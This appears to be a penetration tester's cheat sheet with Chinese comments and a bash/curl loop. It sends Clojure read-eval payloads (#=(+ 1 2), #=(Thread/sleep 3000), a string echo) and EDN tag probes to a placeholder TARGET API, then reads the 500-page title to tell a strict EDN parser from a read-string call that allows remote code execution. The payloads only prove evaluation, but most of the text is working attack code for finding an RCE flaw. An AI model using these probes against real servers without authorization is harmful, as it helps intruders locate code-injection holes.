# 判据速查（同一 payload，看 500 页 title）
# A) clojure.edn/read-string / clojure.lang.EdnReader（严格 EDN，#= 无 dispatch）
#    -> RuntimeException: No dispatch macro for: =
# B) clojure.core/read-string 且 *read-eval* false
#    -> RuntimeException: EvalReader not allowed when *read-eval* is false.
# C) clojure.core/read-string 且 *read-eval* true（可 RCE）
#    -> 表达式被求值，无 reader 异常；用 #=(throw (Exception. "PROOF")) 会回显 PROOF，
#       或 #=(Thread/sleep 3000) 产生 ≥3s 延迟
# 标签对照（确认是真的 EDN reader 而不是别的 parser）：
#    #inst "2020-01-01T00:00:00.000-00:00"  -> 解析为 java.util.Date
#    #uuid "00000000-0000-0000-0000-000000000000" -> java.util.UUID
#    #foo 1 -> RuntimeException: No reader function for tag foo
# 若服务端传入自定义 :readers，则需要知道 tag 名（从 JS bundle / 服务端代码取）

for b in '#=(+ 1 2)' '#=(str "EVAL_PROOF")' '#=(Thread/sleep 3000)' \
         '#inst "2020-01-01T00:00:00.000-00:00"' '#foo 1'; do
  echo "== $b"
  curl -sS -m 30 -X POST -H 'Content-Type: application/edn' --data-binary "$b" \
    "https://TARGET/api/v1/NS/action" | grep -oE '<title>[^<]*</title>'
  sleep 10
done